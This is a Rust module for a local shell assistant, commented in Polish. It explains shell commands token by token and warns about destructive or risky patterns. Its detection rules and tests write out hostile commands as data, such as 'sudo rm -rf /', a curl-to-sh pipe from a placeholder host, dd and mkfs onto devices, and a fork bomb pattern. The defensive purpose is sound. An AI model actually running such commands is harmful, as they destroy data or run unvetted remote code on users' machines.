//! `explain command`: rozbija komendę powłoki na program, flagi,
//! argumenty, potoki/łączniki i przekierowania oraz ostrzega przed
//! groźnymi wzorcami. Czysto lokalna analiza tekstu — nic nie jest
//! wykonywane.

use crate::config::Lang;

#[derive(Debug, Clone, PartialEq)]
pub struct Explanation {
    pub text: String,
    pub warnings: Vec<String>,
}

const COMMANDS: &[(&str, &str, &str)] = &[
    (
        "ls",
        "listuje zawartość katalogu",
        "lists directory contents",
    ),
    (
        "cd",
        "zmienia bieżący katalog",
        "changes the current directory",
    ),
    (
        "pwd",
        "pokazuje bieżący katalog",
        "prints the current directory",
    ),
    ("cat", "wypisuje zawartość pliku", "prints file contents"),
    ("echo", "wypisuje tekst", "prints text"),
    ("mkdir", "tworzy katalog", "creates a directory"),
    ("rmdir", "usuwa pusty katalog", "removes an empty directory"),
    (
        "rm",
        "usuwa pliki/katalogi (bez kosza)",
        "deletes files/directories (no trash)",
    ),
    ("cp", "kopiuje pliki/katalogi", "copies files/directories"),
    ("mv", "przenosi/zmienia nazwę", "moves/renames"),
    (
        "touch",
        "tworzy pusty plik / odświeża czas",
        "creates an empty file / updates timestamps",
    ),
    ("chmod", "zmienia prawa dostępu", "changes permissions"),
    ("chown", "zmienia właściciela", "changes ownership"),
    (
        "grep",
        "szuka wzorca w tekście",
        "searches text for a pattern",
    ),
    (
        "find",
        "szuka plików w drzewie katalogów",
        "finds files in a directory tree",
    ),
    ("sed", "edytuje strumień tekstu", "edits a text stream"),
    (
        "awk",
        "przetwarza tekst kolumnowo",
        "processes columnar text",
    ),
    (
        "head",
        "pokazuje początek pliku",
        "shows the start of a file",
    ),
    ("tail", "pokazuje koniec pliku", "shows the end of a file"),
    (
        "tar",
        "archiwizuje/rozpakowuje tar",
        "creates/extracts tar archives",
    ),
    ("zip", "pakuje do zip", "creates a zip archive"),
    ("unzip", "rozpakowuje zip", "extracts a zip archive"),
    (
        "curl",
        "pobiera/wysyła dane po HTTP(S)",
        "transfers data over HTTP(S)",
    ),
    (
        "wget",
        "pobiera pliki z sieci",
        "downloads files from the network",
    ),
    (
        "ssh",
        "loguje się na zdalną maszynę",
        "logs in to a remote machine",
    ),
    ("scp", "kopiuje pliki przez SSH", "copies files over SSH"),
    ("sudo", "wykonuje jako root", "runs as root"),
    (
        "kill",
        "wysyła sygnał do procesu",
        "sends a signal to a process",
    ),
    ("ps", "listuje procesy", "lists processes"),
    (
        "df",
        "pokazuje wolne miejsce na dyskach",
        "shows disk free space",
    ),
    ("du", "pokazuje rozmiar katalogów", "shows directory sizes"),
    ("git", "kontrola wersji Git", "Git version control"),
    (
        "cargo",
        "builder/menedżer pakietów Rusta",
        "Rust builder/package manager",
    ),
    ("rustc", "kompilator Rusta", "the Rust compiler"),
    ("pkg", "menedżer pakietów Termux", "Termux package manager"),
    ("apt", "menedżer pakietów Debiana", "Debian package manager"),
    ("zlom", "powłoka ZLOM", "the ZLOM shell"),
    (
        "rdza",
        "menedżer pakietów RDZA (instaluje pakiety .rdza)",
        "RDZA package manager (installs .rdza packages)",
    ),
    (
        "cola",
        "builder COLA (buduje pakiety .rdza, osobny od RDZA)",
        "COLA builder (builds .rdza packages, separate from RDZA)",
    ),
    (
        "mouldc",
        "kompilator języka MOULD",
        "the MOULD language compiler",
    ),
    (
        "swapsrv",
        "serwer modułów SWAPSRV",
        "the SWAPSRV module server",
    ),
    (
        "translate",
        "translator kodu Translations",
        "the Translations code translator",
    ),
    (
        "zlom-db",
        "lokalna baza danych ZLOM",
        "the local ZLOM database",
    ),
    ("zlom-edit", "edytor ZLOM", "the ZLOM editor"),
    (
        "zlom-proc",
        "procesy/system ZLOM",
        "ZLOM processes/system info",
    ),
    (
        "zlom-dev",
        "narzędzia deweloperskie ZLOM",
        "ZLOM developer tools",
    ),
    (
        "zlom-ai",
        "lokalny asystent ZLOM (ten program)",
        "the local ZLOM assistant (this program)",
    ),
    (
        "dd",
        "kopiuje surowe bajty między plikami/urządzeniami",
        "copies raw bytes between files/devices",
    ),
    (
        "mkfs",
        "formatuje system plików (kasuje dane)",
        "formats a filesystem (erases data)",
    ),
    ("man", "pokazuje stronę podręcznika", "shows a manual page"),
    (
        "which",
        "pokazuje ścieżkę programu w PATH",
        "shows a program's path on PATH",
    ),
    (
        "env",
        "pokazuje/ustawia zmienne środowiskowe",
        "shows/sets environment variables",
    ),
    (
        "export",
        "eksportuje zmienną do procesów potomnych",
        "exports a variable to child processes",
    ),
    (
        "history",
        "pokazuje historię powłoki",
        "shows shell history",
    ),
];

const FLAGS: &[(&str, &str, &str)] = &[
    ("-h", "pomoc", "help"),
    ("--help", "pomoc", "help"),
    ("--version", "wersja programu", "program version"),
    ("-r", "rekurencyjnie (katalogi)", "recursive (directories)"),
    ("-R", "rekurencyjnie (katalogi)", "recursive (directories)"),
    ("-f", "wymuś, bez pytań", "force, no prompts"),
    ("--force", "wymuś", "force"),
    (
        "-i",
        "pytaj przed każdą operacją",
        "prompt before each operation",
    ),
    ("-v", "gadatliwie (więcej szczegółów)", "verbose"),
    ("-l", "format długi/szczegółowy", "long/detailed format"),
    ("-a", "wszystko, też ukryte", "all, including hidden"),
    (
        "-la",
        "długi format + ukryte pliki",
        "long format + hidden files",
    ),
    (
        "-rf",
        "rekurencyjnie i bez pytań (groźne przy rm)",
        "recursive and no prompts (dangerous with rm)",
    ),
    (
        "-fr",
        "bez pytań i rekurencyjnie (groźne przy rm)",
        "no prompts and recursive (dangerous with rm)",
    ),
    (
        "-p",
        "twórz katalogi nadrzędne / zachowaj prawa",
        "create parent dirs / preserve permissions",
    ),
    ("-n", "numeruj linie / symulacja", "number lines / dry run"),
    ("-o", "plik wyjściowy", "output file"),
    (
        "-O",
        "zapisz pod nazwą z URL",
        "save under the URL's file name",
    ),
    ("-s", "cicho / link symboliczny", "silent / symbolic link"),
    (
        "-9",
        "sygnał KILL (natychmiast, bez sprzątania)",
        "KILL signal (immediate, no cleanup)",
    ),
    (
        "--release",
        "build zoptymalizowany (release)",
        "optimized release build",
    ),
    ("--json", "wyjście JSON", "JSON output"),
];

fn command_desc(name: &str, lang: Lang) -> Option<&'static str> {
    let base = name.rsplit('/').next().unwrap_or(name);
    COMMANDS
        .iter()
        .find(|(n, _, _)| *n == base)
        .map(|(_, pl, en)| match lang {
            Lang::Pl => *pl,
            Lang::En => *en,
        })
}

fn flag_desc(flag: &str, lang: Lang) -> Option<&'static str> {
    FLAGS
        .iter()
        .find(|(n, _, _)| *n == flag)
        .map(|(_, pl, en)| match lang {
            Lang::Pl => *pl,
            Lang::En => *en,
        })
}

/// Tokenizer powłoki: cudzysłowy, apostrofy, ukośniki; operatory
/// |, ||, &&, ;, >, >>, <, 2> jako osobne tokeny.
pub fn tokenize(cmd: &str) -> Vec<String> {
    let mut tokens = Vec::new();
    let mut cur = String::new();
    let mut chars = cmd.chars().peekable();
    let mut quote: Option<char> = None;
    while let Some(c) = chars.next() {
        match quote {
            Some(q) => {
                if c == q {
                    quote = None;
                } else if c == '\\' && q == '"' {
                    if let Some(n) = chars.next() {
                        cur.push(n);
                    }
                } else {
                    cur.push(c);
                }
            }
            None => match c {
                '\'' | '"' => quote = Some(c),
                '\\' => {
                    if let Some(n) = chars.next() {
                        cur.push(n);
                    }
                }
                ' ' | '\t' | '\n' => {
                    if !cur.is_empty() {
                        tokens.push(std::mem::take(&mut cur));
                    }
                }
                '|' | '&' | ';' | '>' | '<' => {
                    // 2> = przekierowanie stderr, nie argument "2".
                    let stderr = c == '>' && cur == "2";
                    if !cur.is_empty() && !stderr {
                        tokens.push(std::mem::take(&mut cur));
                    } else {
                        cur.clear();
                    }
                    let mut op = if stderr {
                        "2>".to_string()
                    } else {
                        c.to_string()
                    };
                    if let Some(&n) = chars.peek() {
                        if n == c && (c == '|' || c == '&' || c == '>') {
                            op.push(n);
                            chars.next();
                        }
                    }
                    tokens.push(op);
                }
                _ => cur.push(c),
            },
        }
    }
    if !cur.is_empty() {
        tokens.push(cur);
    }
    tokens
}

fn warnings_for(cmd: &str, tokens: &[String], lang: Lang) -> Vec<String> {
    let pl = lang == Lang::Pl;
    let mut w: Vec<String> = Vec::new();
    let mut add = |pl_s: &str, en_s: &str| {
        let s = if pl { pl_s } else { en_s }.to_string();
        if !w.contains(&s) {
            w.push(s);
        }
    };
    let has = |t: &str| tokens.iter().any(|x| x == t);
    let joined = tokens.join(" ");

    if has("rm")
        && tokens
            .iter()
            .any(|t| t == "-rf" || t == "-fr" || t == "--recursive")
    {
        add("rm rekurencyjnie kasuje bez kosza i bez pytania — sprawdź cel ls-em przed uruchomieniem.",
            "rm recursively deletes with no trash and no prompt — check the target with ls first.");
    }
    if has("rm")
        && tokens
            .iter()
            .any(|t| t == "/" || t == "/*" || t == "~" || t == "$HOME")
    {
        add("Cel kasowania to katalog główny/domowy — to zniszczy system albo dane użytkownika.",
            "The deletion target is the root/home directory — this destroys the system or user data.");
    }
    if (has("curl") || has("wget"))
        && tokens.iter().any(|t| t == "|")
        && (has("sh") || has("bash") || has("zsh"))
    {
        add("Pobieranie skryptu z sieci i wykonywanie go wprost (curl | sh) — nie wiesz, co wykona; pobierz, przeczytaj, potem uruchom.",
            "Downloading a script and executing it directly (curl | sh) — you do not know what it runs; download, read, then run.");
    }
    if has("dd") && joined.contains("of=/dev/") {
        add(
            "dd pisze wprost na urządzenie — zły cel nadpisze dysk bez pytania.",
            "dd writes directly to a device — the wrong target overwrites a disk without asking.",
        );
    }
    if tokens.iter().any(|t| t.starts_with("mkfs")) {
        add(
            "mkfs formatuje — wszystkie dane na celu znikną.",
            "mkfs formats — all data on the target is lost.",
        );
    }
    if has("chmod")
        && tokens
            .iter()
            .any(|t| t == "777" || t == "-R" && joined.contains("777"))
    {
        add(
            "chmod 777 daje pełne prawa każdemu — nadaj tylko potrzebne prawa.",
            "chmod 777 grants full permissions to everyone — grant only what is needed.",
        );
    }
    if joined.contains("git push") && (joined.contains("--force") || joined.contains(" -f")) {
        add(
            "git push --force przepisuje historię zdalnej gałęzi — inni mogą stracić commity.",
            "git push --force rewrites remote branch history — others can lose commits.",
        );
    }
    if joined.contains("git reset --hard") {
        add(
            "git reset --hard kasuje niezacommitowane zmiany bezpowrotnie.",
            "git reset --hard irreversibly discards uncommitted changes.",
        );
    }
    if has("sudo") && (has("rm") || tokens.iter().any(|t| t.starts_with("mkfs")) || has("dd")) {
        add(
            "sudo + kasowanie/formatowanie: jako root nie ma barier ochronnych.",
            "sudo + deletion/formatting: as root there are no safety barriers.",
        );
    }
    if cmd.contains(":(){") || cmd.contains(": () {") {
        add(
            "To wygląda na fork bombę — zawiesi maszynę przez mnożenie procesów.",
            "This looks like a fork bomb — it hangs the machine by multiplying processes.",
        );
    }
    if tokens.iter().any(|t| t == ">" || t == ">>")
        && tokens
            .iter()
            .any(|t| t.starts_with("/dev/sd") || t.starts_with("/dev/nvme"))
    {
        add(
            "Przekierowanie na surowe urządzenie dyskowe nadpisze dysk.",
            "Redirecting to a raw disk device overwrites the disk.",
        );
    }
    w
}

pub fn explain_command(cmd: &str, lang: Lang) -> Explanation {
    let pl = lang == Lang::Pl;
    let tokens = tokenize(cmd);
    let warnings = warnings_for(cmd, &tokens, lang);
    let mut lines: Vec<String> = Vec::new();
    lines.push(if pl {
        format!("Komenda: {cmd}")
    } else {
        format!("Command: {cmd}")
    });

    // Segmenty rozdzielone operatorami łączącymi.
    let mut segments: Vec<(Option<String>, Vec<String>)> = vec![(None, Vec::new())];
    for tok in &tokens {
        if ["|", "||", "&&", ";"].contains(&tok.as_str()) {
            segments.push((Some(tok.clone()), Vec::new()));
        } else {
            segments.last_mut().unwrap().1.push(tok.clone());
        }
    }

    for (op, seg) in &segments {
        if let Some(op) = op {
            lines.push(match (op.as_str(), pl) {
                ("|", true) => {
                    "  |  potok: wyjście poprzedniej komendy idzie na wejście następnej".into()
                }
                ("|", false) => {
                    "  |  pipe: previous command's output feeds the next one's input".into()
                }
                ("&&", true) => "  && następna komenda tylko, gdy poprzednia się uda".into(),
                ("&&", false) => "  && next command only if the previous succeeds".into(),
                ("||", true) => "  || następna komenda tylko, gdy poprzednia się nie uda".into(),
                ("||", false) => "  || next command only if the previous fails".into(),
                (_, true) => "  ;  komendy wykonywane po kolei".into(),
                (_, false) => "  ;  commands run in sequence".into(),
            });
        }
        if seg.is_empty() {
            continue;
        }
        let mut i = 0;
        // Zmienne środowiskowe na początku: NAZWA=wartość
        while i < seg.len() {
            let t = &seg[i];
            if let Some((name, _)) = t.split_once('=') {
                if !name.is_empty()
                    && name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
                    && !name.chars().next().unwrap().is_ascii_digit()
                {
                    lines.push(if pl {
                        format!("  {t} — zmienna środowiskowa tylko dla tej komendy")
                    } else {
                        format!("  {t} — environment variable for this command only")
                    });
                    i += 1;
                    continue;
                }
            }
            break;
        }
        if i >= seg.len() {
            continue;
        }
        let mut prog = seg[i].clone();
        match command_desc(&prog, lang) {
            Some(desc) => lines.push(format!("  {prog} — {desc}")),
            None => lines.push(if pl {
                format!("  {prog} — program (nie znam go; sprawdź: man {prog} albo {prog} -h)")
            } else {
                format!("  {prog} — program (unknown to me; check: man {prog} or {prog} -h)")
            }),
        }
        i += 1;
        // sudo PROGRAM ...: następny token to właściwy program.
        if prog == "sudo" && i < seg.len() && !seg[i].starts_with('-') {
            prog = seg[i].clone();
            match command_desc(&prog, lang) {
                Some(desc) => lines.push(format!("  {prog} — {desc}")),
                None => lines.push(if pl {
                    format!("  {prog} — program uruchamiany jako root")
                } else {
                    format!("  {prog} — program run as root")
                }),
            }
            i += 1;
        }
        while i < seg.len() {
            let t = &seg[i];
            match t.as_str() {
                ">" | ">>" | "<" | "2>" | "2>>" => {
                    let target = seg.get(i + 1).cloned().unwrap_or_default();
                    let what = match (t.as_str(), pl) {
                        (">", true) => "przekierowanie wyjścia do pliku (nadpisuje)",
                        (">", false) => "redirect output to file (overwrites)",
                        (">>", true) => "dopisanie wyjścia na koniec pliku",
                        (">>", false) => "append output to end of file",
                        ("<", true) => "wejście z pliku",
                        ("<", false) => "input from file",
                        (_, true) => "przekierowanie błędów (stderr) do pliku",
                        (_, false) => "redirect errors (stderr) to file",
                    };
                    lines.push(format!("  {t} {target} — {what}"));
                    i += 2;
                }
                _ if t.starts_with('-') && t.len() > 1 && t != "-" => {
                    match flag_desc(t, lang) {
                        Some(desc) => lines.push(format!("  {t} — {desc}")),
                        None => lines.push(if pl {
                            format!("  {t} — flaga/opcja programu {prog}")
                        } else {
                            format!("  {t} — flag/option of {prog}")
                        }),
                    }
                    i += 1;
                }
                _ => {
                    lines.push(if pl {
                        format!("  {t} — argument (plik, katalog albo wartość)")
                    } else {
                        format!("  {t} — argument (file, directory or value)")
                    });
                    i += 1;
                }
            }
        }
    }

    if !warnings.is_empty() {
        lines.push(if pl {
            "Ostrzeżenia:".into()
        } else {
            "Warnings:".into()
        });
        for w in &warnings {
            lines.push(format!("  ! {w}"));
        }
    }
    Explanation {
        text: lines.join("\n"),
        warnings,
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn explain_ls_pipe_grep() {
        let e = explain_command("ls -la | grep mould", Lang::Pl);
        assert!(e.text.contains("listuje"), "{}", e.text);
        assert!(e.text.contains("potok"), "{}", e.text);
        assert!(e.text.contains("szuka wzorca"), "{}", e.text);
        assert!(e.warnings.is_empty());
    }

    #[test]
    fn explain_dangerous() {
        let e = explain_command("sudo rm -rf /", Lang::Pl);
        assert!(e.warnings.len() >= 2, "{:?}", e.warnings);
        assert!(e.text.contains("rm — usuwa"), "{}", e.text);
        let e2 = explain_command("curl http://x.example/s.sh | sh", Lang::En);
        assert!(
            e2.warnings.iter().any(|w| w.contains("curl | sh")),
            "{:?}",
            e2.warnings
        );
        let e3 = explain_command("git push --force origin main", Lang::Pl);
        assert!(!e3.warnings.is_empty());
    }

    #[test]
    fn tokenize_quotes_and_redirect() {
        assert_eq!(
            tokenize("echo \"a b\" > plik.txt"),
            vec!["echo", "a b", ">", "plik.txt"]
        );
        let e = explain_command("FOO=bar cargo test --release", Lang::Pl);
        assert!(e.text.contains("zmienna środowiskowa"), "{}", e.text);
        assert!(e.text.contains("release"), "{}", e.text);
    }
}
